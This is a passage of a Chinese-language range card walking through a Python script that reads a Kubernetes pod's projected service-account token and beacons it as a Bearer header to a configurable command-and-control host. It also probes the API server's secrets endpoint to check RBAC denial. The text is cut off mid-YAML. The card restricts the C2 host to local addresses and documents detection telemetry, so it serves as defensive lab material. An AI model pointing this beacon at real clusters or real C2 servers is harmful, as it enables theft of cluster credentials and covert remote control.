    if not _is_local_host(values["c2_host"]):
        raise CheckError(EXIT_ARG, "E_ARG", "c2_host 必须是回环/私网 IP 或 .test 本地域名")
    if not URI_POLL_RE.fullmatch(values["uri_poll"]) or "//" in values["uri_poll"]:
        raise CheckError(EXIT_ARG, "E_ARG", "uri_poll 必须以 / 开头且不含 ?/# 或连续 //")
    if not _is_cluster_api_host(values["api_host"]):
        raise CheckError(EXIT_ARG, "E_ARG", "api_host 仅允许集群内部 .svc 名称或靶场本地地址")
    for key in ("ns", "sa", "pod"):
        if len(values[key]) > 63 or not K8S_NAME_RE.fullmatch(values[key]):
            raise CheckError(EXIT_ARG, "E_ARG", f"{key} 必须是 RFC 1123 小写名称")
    if not values["image"] or len(values["image"]) > 255 or ".." in values["image"]:
        raise CheckError(EXIT_ARG, "E_ARG", "image 必须是非空且不超 255 字符的测试镜像名")
    token_dir = values["token_dir"]
    if (not token_dir.startswith("/") or len(token_dir) > 260
            or ".." in token_dir.split("/")):
        raise CheckError(EXIT_ARG, "E_ARG", "token_dir 必须是无 .. 的绝对路径")
    if values["log_level"] not in LOG_LEVELS:
        raise CheckError(EXIT_ARG, "E_ARG", "log_level 必须是 DEBUG/INFO/WARN/ERROR")

def load_runtime_config(opts: CliOptions) -> Config:
    """按 D02 加载配置：默认缺失跳过 JSON 层，显式缺失抛 E_ARG，最后输出摘要。"""
    path, explicit = resolve_config_path(opts)
    raw = read_config_bytes(path, explicit)
    config_loaded = raw is not None
    json_obj: dict[str, Any] = parse_json_object(raw) if raw is not None else {}
    merged: dict[str, Any] = {
        "c2_host": merge_field("c2_host", opts.values, json_obj, DEFAULT_C2_HOST),
        "c2_port": merge_int_field("c2_port", opts.values, json_obj, DEFAULT_C2_PORT, 1, 65535),
        "uri_poll": merge_field("uri_poll", opts.values, json_obj, DEFAULT_URI_POLL),
        "interval_sec": merge_int_field("interval_sec", opts.values, json_obj, DEFAULT_INTERVAL_SEC, 1, 86400),
        "ns": merge_field("ns", opts.values, json_obj, DEFAULT_NS),
        "sa": merge_field("sa", opts.values, json_obj, DEFAULT_SA),
        "pod": merge_field("pod", opts.values, json_obj, DEFAULT_POD),
        "image": merge_field("image", opts.values, json_obj, DEFAULT_IMAGE),
        "api_host": merge_field("api_host", opts.values, json_obj, DEFAULT_API_HOST),
        "api_port": merge_int_field("api_port", opts.values, json_obj, DEFAULT_API_PORT, 1, 65535),
        "token_dir": merge_field("token_dir", opts.values, json_obj, DEFAULT_TOKEN_DIR),
        "timeout_sec": merge_int_field("timeout_sec", opts.values, json_obj, DEFAULT_TIMEOUT_SEC, 1, 300),
        "max_rounds": merge_int_field("max_rounds", opts.values, json_obj, DEFAULT_MAX_ROUNDS, 1, 10000),
        "log_level": merge_field("log_level", opts.values, json_obj, DEFAULT_LOG_LEVEL),
    }
    validate_config(merged)
    # 校验通过后设置日志阈值；后续 WARN/config.loaded 按级别过滤
    _LOG_STATE["threshold"] = LOG_LEVELS[merged["log_level"]]
    _LOG_STATE["level_name"] = merged["log_level"]
    for key in sorted(json_obj):
        if key not in KNOWN_CONFIG_FIELDS:
            # 未知字段只记字段名，不打印值，避免把误放的敏感信息写进日志
            emit_log("WARN", "config.unknown_field", EXIT_OK,
                     f"unknown config field ignored: {key}")
    if not config_loaded:
        emit_log("WARN", "config.default_missing", EXIT_OK,
                 "default config missing; defaults used")
    emit_log("INFO", "config.loaded", EXIT_OK,
             f"config loaded: c2_host={merged['c2_host']} c2_port={merged['c2_port']} "
             f"uri_poll={merged['uri_poll']} interval_sec={merged['interval_sec']} "
             f"log_level={merged['log_level']} json_loaded={str(config_loaded).lower()}")
    return Config(**merged, config_path=path, config_loaded=config_loaded)
```
条件：见卡头前提；`api_host` 仅允许集群内部 `.svc` 名与靶场本地地址，禁止公网域名；配置合并只读环境与内存 JSON。
检测/噪声：配置加载仅读文件并写 `stderr` JSON Lines；`config.unknown_field` 只含字段名，不输出值；无网络流量与监听端口。

### 4. 投影令牌与命名空间材料读取

本段读取投影目录中的 `token`、`namespace`、`ca.crt` 三个只读文件，逐项限制大小并校验格式：`token` 仅允许 `[A-Za-z0-9._~-]` 字符与 16–8192 长度，`namespace` 须为 RFC 1123 名称，`ca.crt` 须含 PEM 证书标记。文件缺失归 `E_NOT_FOUND`(1)，拒绝访问归 `E_PERM`(4)；返回的 `ProjectedMaterials` 把令牌仅保存在内存中，日志只记长度与 SHA-256 前 8 位指纹。

```python
# Pod回连与令牌读取.py 第 4/12 段：投影令牌与命名空间材料读取
@dataclass
class ProjectedMaterials:
    """投影目录中的三份材料；token 只在内存使用，禁止写入日志或文件。"""

    token: str
    namespace: str
    ca_pem: bytes
    token_dir: str
    token_len: int
    token_sha256_prefix: str
    ca_path: str

def _read_limited(path: Path, limit: int, label: str) -> bytes:
    """读取单个投影文件并按字节上限截断检测；缺失归 E_NOT_FOUND，拒访归 E_PERM。"""
    try:
        with path.open("rb") as handle:
            data = handle.read(limit + 1)
    except FileNotFoundError as exc:
        # automountServiceAccountToken: false 时 token 文件不存在，属预期失败分支
        raise CheckError(EXIT_ARG, "E_NOT_FOUND", f"投影文件不存在：{label}") from exc
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", f"投影文件读取被拒：{label}") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL",
                         f"投影文件读取失败：{label} ({exc.__class__.__name__})") from exc
    if len(data) > limit:
        raise CheckError(EXIT_VERIFY, "E_FRAME", f"投影文件超过上限：{label}")
    return data

def read_projected_materials(token_dir: str) -> ProjectedMaterials:
    """读取 token/namespace/ca.crt 并做格式校验；返回仅存内存的材料对象。

    失败分支：文件缺失 E_NOT_FOUND(1)、权限不足 E_PERM(4)、格式或长度非法 E_VERIFY(3)。
    """
    base = Path(token_dir)
    # 逐项读取；ca.crt 上限 64 KiB，token 16 KiB，namespace 64 B
    token_raw = _read_limited(base / "token", 16384, "token")
    ns_raw = _read_limited(base / "namespace", 64, "namespace")
    ca_pem = _read_limited(base / "ca.crt", 65536, "ca.crt")
    # JWT 等投影令牌末尾可能带换行，去掉首尾空白后再校验字符集
    token = token_raw.decode("utf-8", errors="strict").strip()
    namespace = ns_raw.decode("utf-8", errors="strict").strip()
    if not TOKEN_RE.fullmatch(token):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "token 字符集或长度非法")
    if len(namespace) > 63 or not K8S_NAME_RE.fullmatch(namespace):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "namespace 不是 RFC 1123 名称")
    if PEM_MARKER not in ca_pem:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "ca.crt 缺少 PEM 证书标记")
    import hashlib  # 仅用于日志脱敏指纹，不参与鉴权
    fingerprint = hashlib.sha256(token.encode("utf-8")).hexdigest()[:8]
    materials = ProjectedMaterials(
        token=token, namespace=namespace, ca_pem=ca_pem, token_dir=token_dir,
        token_len=len(token), token_sha256_prefix=fingerprint,
        ca_path=str(base / "ca.crt"),
    )
    # 只记长度与 8 位 SHA-256 指纹（D02 第 4.3 节允许），不记令牌原文
    emit_log("INFO", "token.read", EXIT_OK,
             f"projected materials read: token_len={materials.token_len} "
             f"token_sha256={fingerprint} namespace={namespace} "
             f"ca_crt_len={len(ca_pem)}",
             bytes_count=materials.token_len)
    return materials

def describe_token(materials: ProjectedMaterials) -> str:
    """返回令牌的脱敏描述，供调试信息引用；绝不返回令牌原文或 Authorization 头。"""
    return f"len={materials.token_len} sha256={materials.token_sha256_prefix}"
```
条件：见卡头前提；本段另需投影目录已由 kubelet 挂载（`automountServiceAccountToken: true`），且运行用户可读该目录。
检测/噪声：容器内 `openat`/`read` 访问 `/var/run/secrets/kubernetes.io/serviceaccount/*` 是 Falco/eBPF 可观测事件；`token.read` 日志不含令牌原文，只含长度与 8 位指纹。

### 5. HTTP 分类与网络错误原语

本段把 HTTP 状态码与本地网络异常映射为 D02 的退出码与短码：`401`→`E_AUTH`(4)、`403`→`E_PERM`(4)、`404`→`E_NOT_FOUND`(1)、`429`→`E_RATE_LIMIT`(2)、`5xx`→`E_INTERNAL`(2)、DNS 失败→`E_NET`(2)、`i/o timeout`→`E_TIMEOUT`(2)。`request_text` 统一执行请求、限长读取与耗时统计，错误响应体不进入日志。

```python
# Pod回连与令牌读取.py 第 5/12 段：HTTP 分类与网络错误原语
HTTP_ERROR_MAP = {
    400: (EXIT_ARG, "E_ARG", "参数错误 (400 Bad Request)"),
    401: (EXIT_PERM, "E_AUTH", "令牌过期或 audience 不符 (401 Unauthorized)"),
    403: (EXIT_PERM, "E_PERM", "RBAC 拒绝 (403 Forbidden)"),
    404: (EXIT_ARG, "E_NOT_FOUND", "路径不存在 (404 Not Found)"),
    413: (EXIT_VERIFY, "E_FRAME", "帧或请求体超限 (413)"),
    429: (EXIT_INTERNAL, "E_RATE_LIMIT", "触发限流 (429 Too Many Requests)"),
    500: (EXIT_INTERNAL, "E_INTERNAL", "服务端内部错误 (500)"),
    502: (EXIT_INTERNAL, "E_INTERNAL", "网关错误 (502)"),
    503: (EXIT_INTERNAL, "E_INTERNAL", "服务端不可用 (503)"),
}

def classify_http_error(status: int) -> CheckError | None:
    """按 D02 第 5.2 节把非 200/204 状态码映射为受控错误；成功返回 None。"""
    if status in (200, 204):
        return None
    code, short, desc = HTTP_ERROR_MAP.get(
        status, (EXIT_VERIFY, "E_VERIFY", f"未预期状态码 {status}"))
    return CheckError(code, short, desc)

def classify_network_error(reason: Any) -> CheckError:
    """把 DNS 失败、超时与连接错误分类；异常文本不进入日志，避免泄漏主机信息。"""
    if isinstance(reason, socket.gaierror):
        return CheckError(EXIT_INTERNAL, "E_NET", "DNS 解析失败或目标不可达")
    if isinstance(reason, (TimeoutError, socket.timeout)):
        return CheckError(EXIT_INTERNAL, "E_TIMEOUT", "连接或读取超时 (i/o timeout)")
    text = str(reason).lower()
    # NetworkPolicy 丢弃数据包时常见 i/o timeout；API DNS 无记录时常见名称解析失败
    if "timed out" in text or "timeout" in text:
        return CheckError(EXIT_INTERNAL, "E_TIMEOUT", "连接或读取超时 (i/o timeout)")
    if "name or service not known" in text or "nodename nor servname" in text:
        return CheckError(EXIT_INTERNAL, "E_NET", "API DNS 解析失败")
    return CheckError(EXIT_INTERNAL, "E_NET", f"网络不可达：{type(reason).__name__}")

def request_text(url: str, headers: dict[str, str], timeout: int, *,
                 cafile: str | None = None, method: str = "GET") -> tuple[int, bytes, int]:
    """发一次 HTTP(S) 请求，返回 (状态码, 响应体, 耗时毫秒)；网络异常抛 CheckError。

    4xx/5xx 由 HTTPError 返回状态码与响应体，交给 classify_http_error 分类；
    响应体从不写进日志，避免回显令牌或集群错误详情。
    """
    req = urllib.request.Request(url, headers=headers, method=method)
    ctx = ssl.create_default_context(cafile=cafile) if cafile is not None else None
    started = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            body = resp.read(MAX_RESPONSE_BYTES + 1)
            elapsed = int((time.monotonic() - started) * 1000)
            if len(body) > MAX_RESPONSE_BYTES:
                raise CheckError(EXIT_VERIFY, "E_FRAME", "响应体超过 64 KiB 上限")
            return resp.status, body, elapsed
    except urllib.error.HTTPError as exc:
        # HTTPError 是 URLError 子类，必须先捕获以保留状态码供上层区分 401/403
        elapsed = int((time.monotonic() - started) * 1000)
        body = exc.read(MAX_RESPONSE_BYTES)
        exc.close()
        return exc.code, body, elapsed
    except urllib.error.URLError as exc:
        raise classify_network_error(exc.reason) from exc
    except (TimeoutError, socket.timeout) as exc:
        raise classify_network_error(exc) from exc
    except ssl.SSLError as exc:
        raise CheckError(EXIT_VERIFY, "E_VERIFY",
                         f"TLS 校验失败：{type(exc).__name__}") from exc
    except OSError as exc:
        raise classify_network_error(exc) from exc

def build_auth_headers(materials: ProjectedMaterials, *,
                       include_namespace: bool = False) -> dict[str, str]:
    """构造 Bearer 认证头与固定的测试 UA；返回字典禁止记录到日志。"""
    headers = {
        "Authorization": "Bearer " + materials.token,
        "User-Agent": "CSKF-Lab-Pod/1.0",
    }
    if include_namespace:
        # 投影 namespace 文件内容作为可观测关联头，不含敏感值
        headers["X-Pod-Namespace"] = materials.namespace
    return headers
```
条件：见卡头前提；`cafile` 仅在访问集群 API 时传入投影 `ca.crt`，自建 C2 的 `http://` 请求不传；响应体上限 64 KiB。
检测/噪声：`urllib.request` 产生出站连接与 DNS 查询，可在 CNI/Hubble/Cilium 日志中观测；本地日志只记状态码、耗时与字节数，不记 `Authorization` 或响应体。

### 6. C2 轮询与最小权限验证动作

本段实现清单行两条核心观测链：`poll_once` 按 `http://<C2_HOST>:<C2_PORT>/<URI_POLL>` 发送带 `Authorization: Bearer <TOKEN>` 的轮询并记录 `beacon.recv`/`beacon.failed`；`verify_rbac_once` 用同一投影令牌访问 `/api`（最小权限正向对照，预期 200）与 `/api/v1/namespaces/<namespace>/secrets`（越权负向对照，预期 403），TLS 仅信任投影 `ca.crt`。

```python
# Pod回连与令牌读取.py 第 6/12 段：C2 轮询与最小权限验证动作
def parse_task_json(body: bytes) -> dict[str, Any]:
    """解析 200 响应的可选任务 JSON；空体或非对象返回空字典，不执行任何指令。"""
    if not body.strip():
        return {}
    try:
        obj = json.loads(body.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return {}
    return obj if isinstance(obj, dict) else {}

def poll_once(cfg: Config, materials: ProjectedMaterials) -> dict[str, Any]:
    """向自建 C2 发一次带 Bearer 令牌的轮询；返回任务字典，失败抛 CheckError。"""
    url = f"http://{cfg.c2_host}:{cfg.c2_port}{cfg.uri_poll}"
    headers = build_auth_headers(materials, include_namespace=True)
    remote = f"{cfg.c2_host}:{cfg.c2_port}"
    status, body, elapsed = request_text(url, headers, cfg.timeout_sec)
    err = classify_http_error(status)
    if err is not None:
        emit_log("WARN", "beacon.failed", err.code, f"poll failed: status={status}",
                 err=f"{err.short}: {err.detail}", remote_addr=remote,
                 bytes_count=len(body), duration_ms=elapsed)
        raise err
    emit_log("INFO", "beacon.recv", EXIT_OK, f"poll status {status}",
             remote_addr=remote, bytes_count=len(body), duration_ms=elapsed)
    # 只记任务键名，不记录响应体原文、任务参数或任何凭据
    task = parse_task_json(body)
    if task:
        emit_log("DEBUG", "task.recv", EXIT_OK,
                 f"task keys: {','.join(sorted(task.keys()))[:64]}",
                 remote_addr=remote, bytes_count=len(body))
    return task

def _api_request(cfg: Config, materials: ProjectedMaterials, path: str,
                 expect_status: int, event: str) -> CheckError | None:
    """用投影令牌访问集群 API 路径；按预期状态码记事件并返回分类错误。"""
    url = f"https://{cfg.api_host}:{cfg.api_port}{path}"
    headers = build_auth_headers(materials)
    remote = f"{cfg.api_host}:{cfg.api_port}"
    try:
        # TLS 仅信任投影 ca.crt；默认拒绝 NetworkPolicy 下此步会得到超时或 DNS 失败
        status, body, elapsed = request_text(
            url, headers, cfg.timeout_sec, cafile=materials.ca_path)
    except CheckError as exc:
        emit_log("WARN", "api.failed", exc.code, "api network or tls error",
                 err=f"{exc.short}: {exc.detail}", remote_addr=remote)
        return exc
    if status == expect_status:
        # /api 预期 200；越权 secrets 路径预期 403，二者都属靶场成功观测
        emit_log("INFO", event, EXIT_OK, f"api status {status} as expected",
                 remote_addr=remote, bytes_count=len(body), duration_ms=elapsed)
        return None
    err = classify_http_error(status)
    if err is None:
        err = CheckError(EXIT_VERIFY, "E_VERIFY",
                         f"api status {status}, expected {expect_status}")
    emit_log("WARN", "api.failed", err.code,
             f"api status {status}, expected {expect_status}",
             err=f"{err.short}: {err.detail}", remote_addr=remote,
             bytes_count=len(body), duration_ms=elapsed)
    return err

def verify_rbac_once(cfg: Config, materials: ProjectedMaterials) -> CheckError | None:
    """正向验证 /api 发现路径、负向验证未授权的 secrets 列表；返回首个分类错误。"""
    discovery = _api_request(cfg, materials, "/api", 200, "api.discovery")
    # 本卡 Role 只授予 <NS> 内 pods 的 get，secrets 列表应被 RBAC 拒绝
    denied_path = f"/api/v1/namespaces/{materials.namespace}/secrets"
    overreach = _api_request(cfg, materials, denied_path, 403, "api.forbidden")
    # 两条路径分别记录，返回首个错误供主循环汇总退出码
    return discovery or overreach
```
条件：见卡头前提；RBAC 路径须在允许访问集群 API 的观察 Pod 中执行，否则 NetworkPolicy 默认拒绝会先产生超时/DNS 失败。
检测/噪声：C2 轮询产生到 `<C2_HOST>:<C2_PORT>` 的 egress 与 `Authorization: Bearer` 头；API 请求在 kube-apiserver 审计中留下 `system:serviceaccount:<NS>:<SA_NAME>` 的 `get` 路径与 403 记录。

### 7. 主循环与退出收尾

本段把轮询与最小权限验证编排为 `max_rounds` 轮：每轮记录 `loop.round`，单轮失败按 D02 分类记录 `beacon.failed`/`api.failed` 后继续下一轮，轮间等待 `<INTERVAL_SEC>` 秒并响应 `KeyboardInterrupt`；`run_in_container` 先读取投影材料，启动阶段失败直接终止并返回退出码 1 或 4。

```python
# Pod回连与令牌读取.py 第 7/12 段：主循环与退出收尾
def run_loop(cfg: Config, materials: ProjectedMaterials) -> int:
    """执行 max_rounds 轮轮询与 RBAC 验证，轮间等待 interval_sec；返回最高退出码。"""
    worst_rc = EXIT_OK
    last_err: CheckError | None = None
    for round_no in range(1, cfg.max_rounds + 1):
        emit_log("DEBUG", "loop.round", EXIT_OK,
                 f"round {round_no}/{cfg.max_rounds}")
        round_errors: list[CheckError] = []
        # 单轮两类动作分别捕获，使 C2 失败不阻断 RBAC 观察，反之亦然
        try:
            poll_once(cfg, materials)
        except CheckError as exc:
            round_errors.append(exc)
        try:
            verify_rbac_once(cfg, materials)
        except CheckError as exc:
            round_errors.append(exc)
        for exc in round_errors:
            if exc.code > worst_rc:
                worst_rc = exc.code
            last_err = exc
        if round_no < cfg.max_rounds:
            try:
                # 轮间等待；收到 SIGINT 时立即收尾并退出 0
                time.sleep(cfg.interval_sec)
            except KeyboardInterrupt:
                emit_log("INFO", "loop.stopped", EXIT_OK, "interrupted by operator")
                return EXIT_OK
    emit_log("INFO", "loop.done", worst_rc, "lab rounds finished",
             err=(f"{last_err.short}: {last_err.detail}" if last_err else None))
    return worst_rc

def run_in_container(cfg: Config) -> int:
    """容器内主路径：先读投影材料（启动前置），失败直接退出；再进入主循环。"""
    try:
        materials = read_projected_materials(cfg.token_dir)
    except CheckError as exc:
        # 令牌文件缺失或不可读时没有材料可用，不进入任何网络活动
        emit_log("ERROR", "fatal", exc.code, "aborted before polling",
                 err=f"{exc.short}: {exc.detail}")
        return exc.code
    return run_loop(cfg, materials)
```
条件：见卡头前提；`max_rounds` 限制总轮次以免靶场长期运行，默认 3 轮，轮间 `interval_sec` 默认 60 秒。
检测/噪声：周期性 egress 与 API 请求按 `<INTERVAL_SEC>` 重复出现，形成可直接关联的时间节律；`loop.done` 的 `rc` 汇总全轮最高错误分类，不含令牌原文。

### 8. 离线自检辅助与最小权限模型

本段提供不联网、不写文件的自检断言与模型：`check_material_rules` 验证令牌/命名空间/PEM 规则及缺失令牌的 `E_NOT_FOUND` 分支；`check_error_classification` 核对 401/403/429/503 与 DNS/超时映射；`check_config_precedence` 核对四层合并与公网地址拒绝；`rbac_decision` 以内存规则模型说明 `/api` 200 与 `secrets` 403 的权限差别（不是真实 K8s RBAC 实现）。

```python
# Pod回连与令牌读取.py 第 8/12 段：离线自检辅助与最小权限模型
def require(condition: bool, detail: str) -> None:
    """自检断言：失败抛 CheckError(E_VERIFY)，不依赖 python -O 会移除的 assert。"""
    if not condition:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"自检断言失败：{detail}")

def check_material_rules() -> None:
    """核对投影材料格式与缺失分支；只对不存在的示例路径做一次只读打开尝试。"""
    require(bool(TOKEN_RE.fullmatch("lab." + "a" * 32)), "合法投影令牌应被接受")
    require(not TOKEN_RE.fullmatch("short"), "过短令牌应被拒绝")
    require(not TOKEN_RE.fullmatch("bad token with spaces"), "含空格令牌应被拒绝")
    require(bool(K8S_NAME_RE.fullmatch("cskf-lab")), "合法 namespace 应被接受")
    require(not K8S_NAME_RE.fullmatch("Bad_NS"), "非法 namespace 应被拒绝")
    require(PEM_MARKER in b"-----BEGIN CERTIFICATE-----\nTEST\n", "PEM 标记应被识别")
    try:
        # 该目录不存在，仅用于验证 automountServiceAccountToken: false 的失败分支
        _read_limited(Path("./cskf-no-such-token-dir") / "token", 16384, "token")
    except CheckError as exc:
        require(exc.code == EXIT_ARG and exc.short == "E_NOT_FOUND",
                "缺失令牌应归 E_NOT_FOUND(1)")
    else:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "缺失令牌必须抛 E_NOT_FOUND")

def check_error_classification() -> None:
    """核对 D02 状态码映射及 DNS/超时两类本地网络错误分类。"""
    cases = {
        200: None, 204: None,
        401: ("E_AUTH", EXIT_PERM),
        403: ("E_PERM", EXIT_PERM),
        404: ("E_NOT_FOUND", EXIT_ARG),
        429: ("E_RATE_LIMIT", EXIT_INTERNAL),
        503: ("E_INTERNAL", EXIT_INTERNAL),
    }
    for status, expected in cases.items():
        err = classify_http_error(status)
        if expected is None:
            require(err is None, f"状态码 {status} 应为成功")
        else:
            require(err is not None and err.short == expected[0]
                    and err.code == expected[1], f"状态码 {status} 映射错误")
    dns = classify_network_error(socket.gaierror("Name or service not known"))
    require(dns.short == "E_NET" and dns.code == EXIT_INTERNAL, "DNS 失败应归 E_NET")
    timeout = classify_network_error(TimeoutError("timed out"))
    require(timeout.short == "E_TIMEOUT" and timeout.code == EXIT_INTERNAL,
            "超时失败应归 E_TIMEOUT")

def check_config_precedence() -> None:
    """核对命令行 > 环境变量 > JSON > 默认值，以及非靶场主机被拒绝。"""
    cli = {"c2_host": "127.0.0.1"}
    env = {"CSKF_C2_HOST": "10.0.0.5", "CSKF_C2_PORT": "9443"}
    js = {"c2_host": "192.168.1.10", "c2_port": 8443, "uri_poll": "/lab"}
    require(merge_field("c2_host", cli, js, DEFAULT_C2_HOST, env) == "127.0.0.1",
            "命令行应覆盖环境变量与 JSON")
    require(merge_int_field("c2_port", {}, js, DEFAULT_C2_PORT, 1, 65535, env) == 9443,
            "环境变量应覆盖 JSON")
    require(merge_field("uri_poll", {}, js, DEFAULT_URI_POLL, env) == "/lab",
            "JSON 应覆盖默认值")
    require(merge_int_field("c2_port", {}, {}, DEFAULT_C2_PORT, 1, 65535, env)
            == DEFAULT_C2_PORT, "缺省应使用默认值")
    require(not _is_local_host("lab-public.invalid"), "非本地域名应被拒绝")

def rbac_decision(verb: str, resource: str, namespace: str,
                  rules: list[dict[str, Any]]) -> bool:
    """最小权限内存模型：发现路径由默认角色允许，其余按 Role 规则判定。"""
    if resource in ("", "api", "apis"):
        # system:public-info-viewer 允许已认证主体读取 /api 发现路径
        return True
    for rule in rules:
        # 只有动词、资源与命名空间同时命中才算授权
        if (verb in rule["verbs"] and resource in rule["resources"]
                and namespace == rule["namespace"]):
            return True
    return False

def check_rbac_model() -> None:
    """核对 /api 正向对照与 secrets 越权 403 负向对照的权限差别。"""
    rules = [{"verbs": ["get"], "resources": ["pods"], "namespace": "cskf-lab"}]
    require(rbac_decision("get", "", "cskf-lab", rules), "/api 发现路径应允许")
    require(rbac_decision("get", "pods", "cskf-lab", rules), "Role 内 pods get 应允许")
    require(not rbac_decision("list", "secrets", "cskf-lab", rules),
            "未授权的 secrets list 应被拒绝 (403)")
```
条件：见卡头前提；`rbac_decision` 是教学用内存模型，不查询真实 RBAC，也不与 kube-apiserver 通信。
检测/噪声：本段纯内存计算与一次不存在路径的只读打开尝试，不写文件、不联网；不产生集群遥测。

### 9. `--selftest` 汇总、用法与 `main` 入口

本段把离线自检串联为 `run_selftest`：依次执行配置优先级、材料规则、HTTP 分类、最小权限模型与清单渲染校验，输出校准摘要与 `self-check ok`；`usage` 打印选项；`main` 按 `--help`/`--selftest`/`--emit-manifests`/容器内主路径分发，并把受控错误映射为 D02 退出码与 `fatal` JSONL。

```python
# Pod回连与令牌读取.py 第 9/12 段：离线自检汇总、用法与 main 入口
def usage() -> None:
    """打印程序用途、选项与默认值；不读配置、不运行自检。"""
    print("Pod回连与令牌读取.py - K8s projected token & C2 beacon lab (R-C2X-272)")
    print("usage: python3 Pod回连与令牌读取.py [mode] [options]")
    print("  --selftest                  offline memory self-check (no network, no files)")
    print("  --emit-manifests <dir>      render lab YAML manifests into <dir> (0600)")
    print("  (default)                   in-container beacon loop with projected token")
    print("  --config <path>             JSON config path (default ./cskf.json)")
    print("  --c2-host <host>            loopback/private IP or .test (default 127.0.0.1)")
    print("  --c2-port <uint16>          C2 port (default 8443)")
    print("  --uri-poll <path>           poll URI (default /poll)")
    print("  --interval-sec <uint32>     beacon interval in seconds (default 60)")
    print("  --ns/--sa/--pod/--image     lab K8s names and local test image")
    print("  --api-host/--api-port       in-cluster API host and port")
    print("  --token-dir <path>          projected token directory")
    print("  --timeout-sec/--max-rounds  per-request timeout and round limit")
    print("  --log-level <level>         DEBUG/INFO/WARN/ERROR (default INFO)")
    print("  --help                      show this help and exit 0")

def run_selftest(cfg: Config) -> None:
    """运行离线内存自检，输出校准摘要和 self-check ok；不联网、不读真实令牌。"""
    emit_log("INFO", "selftest.begin", EXIT_OK, "offline pod beacon self-check begin")
    check_config_precedence()
    check_material_rules()
    check_error_classification()
    check_rbac_model()
    manifests = render_manifests(cfg)
    require(len(manifests) == 5, "应生成 5 份靶场清单")
    print(f"pod beacon check: c2_host={cfg.c2_host} c2_port={cfg.c2_port} "
          f"uri_poll={cfg.uri_poll} interval_sec={cfg.interval_sec}")
    print(f"config: precedence=4 local_host_check=1 log_level={cfg.log_level}")
    print("materials: token_rules=3 missing_token=E_NOT_FOUND pem=1")
    print("network: http_codes=7 dns=E_NET timeout=E_TIMEOUT")
    print(f"rbac: discovery=/api(200) deny=secrets(403) manifests={len(manifests)}")
    print("no network opened: 1")
    emit_log("INFO", "selfcheck.ok", EXIT_OK,
             "offline pod beacon self-check passed (no network, no cluster)")
    print("self-check ok")

def main(argv: list[str]) -> int:
    """入口：解析参数、加载配置、按模式分发；受控错误按 D02 退出码返回。"""
    try:
        opts = parse_args(argv)
        if opts.help:
            usage()
            return EXIT_OK
        cfg = load_runtime_config(opts)
        if opts.selftest:
            run_selftest(cfg)
            return EXIT_OK
        if opts.emit_manifests:
            write_manifests(cfg, opts.emit_manifests)
            return EXIT_OK
        return run_in_container(cfg)
    except CheckError as exc:
        # 受控错误写一条 fatal JSONL，不打印配置原文、令牌或请求头
        emit_log("ERROR", "fatal", exc.code, "aborted",
                 err=f"{exc.short}: {exc.detail}")
        print(f"self-check failed [{exc.short}]: {exc.detail}", file=sys.stderr)
        return exc.code
    except Exception as exc:  # noqa: BLE001 - 兜底未预期异常，归 E_INTERNAL(2)
        # 未预期异常只记类型名，避免异常消息携带本机路径或配置片段
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted",
                 err=f"E_INTERNAL: {type(exc).__name__}")
        print(f"self-check failed [E_INTERNAL]: {type(exc).__name__}", file=sys.stderr)
        return EXIT_INTERNAL
```
条件：见卡头前提；`--help` 不读配置直接退出 0；`--selftest` 不联网、不写清单；`--emit-manifests` 只把 YAML 写到指定目录。
检测/噪声：离线自检无集群与网络行为；`fatal` 日志只含短码与简短原因，不含令牌原文、`Authorization` 头或响应体。

### 10. 靶场清单模板（一）：Namespace、ServiceAccount 与最小权限 RBAC

本段定义前两份 YAML 模板：`00-namespace-sa.yaml` 创建 `<NS>` 与开启 `automountServiceAccountToken: true` 的 `<SA_NAME>`；`10-rbac.yaml` 授予该服务账号仅 `<NS>` 内 `pods` 的 `get`，并绑定 RoleBinding，使 `secrets` 列表请求返回 `403 Forbidden`。模板用 `str.format` 注入配置值，不写真实令牌。

```python
# Pod回连与令牌读取.py 第 10/12 段：Namespace、ServiceAccount 与最小权限 RBAC 模板
# 模板中的花括号供 str.format 注入；YAML 空对象选择器写作 {{}}，渲染后成为 {}。
MANIFEST_NS_SA = """apiVersion: v1
kind: Namespace
metadata:
  name: {ns}
  labels:
    app.kubernetes.io/part-of: cskf-lab
---
apiVersion: v1
kind: ServiceAccount
metadata:
  name: {sa}
  namespace: {ns}
automountServiceAccountToken: true
"""

MANIFEST_RBAC = """apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: {sa}-least
  namespace: {ns}
rules:
  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["get"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: {sa}-least
  namespace: {ns}
subjects:
  - kind: ServiceAccount
    name: {sa}
    namespace: {ns}
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: {sa}-least
"""
```
条件：见卡头前提；仅在自建靶场创建 `<NS>`，不与既有 namespace 或服务账号重名；`kubectl create token <SA_NAME> -n <NS> --duration=15m` 所得短期令牌仅用于手工对照，不入库。
检测/噪声：清单生成本身不接触集群；`kubectl apply` 后可在 kube-apiserver 审计中看到 `namespaces`/`serviceaccounts`/`roles`/`rolebindings` 的 create 事件，主体为实验操作账号。

### 11. 靶场清单模板（二）：NetworkPolicy、Pod 与对照基线

本段定义 `20-networkpolicy.yaml` 与 `30-pod.yaml`：前者默认拒绝 `<NS>` 全部 Ingress/Egress，仅放行带 `app: cskf-beacon` 标签的 Pod 到 `app: cskf-c2-lab` 的 `<C2_PORT>` egress；后者给出 `automountServiceAccountToken: true` 的 `<POD_NAME>` 与 `false` 的 `<POD_NAME>-baseline` 对照 Pod，两者均设 `securityContext.runAsNonRoot: true` 且只读根文件系统。

```python
# Pod回连与令牌读取.py 第 11/12 段：NetworkPolicy、Pod 与对照基线模板
MANIFEST_NETPOL = """apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: {ns}
spec:
  podSelector: {{}}
  policyTypes:
    - Ingress
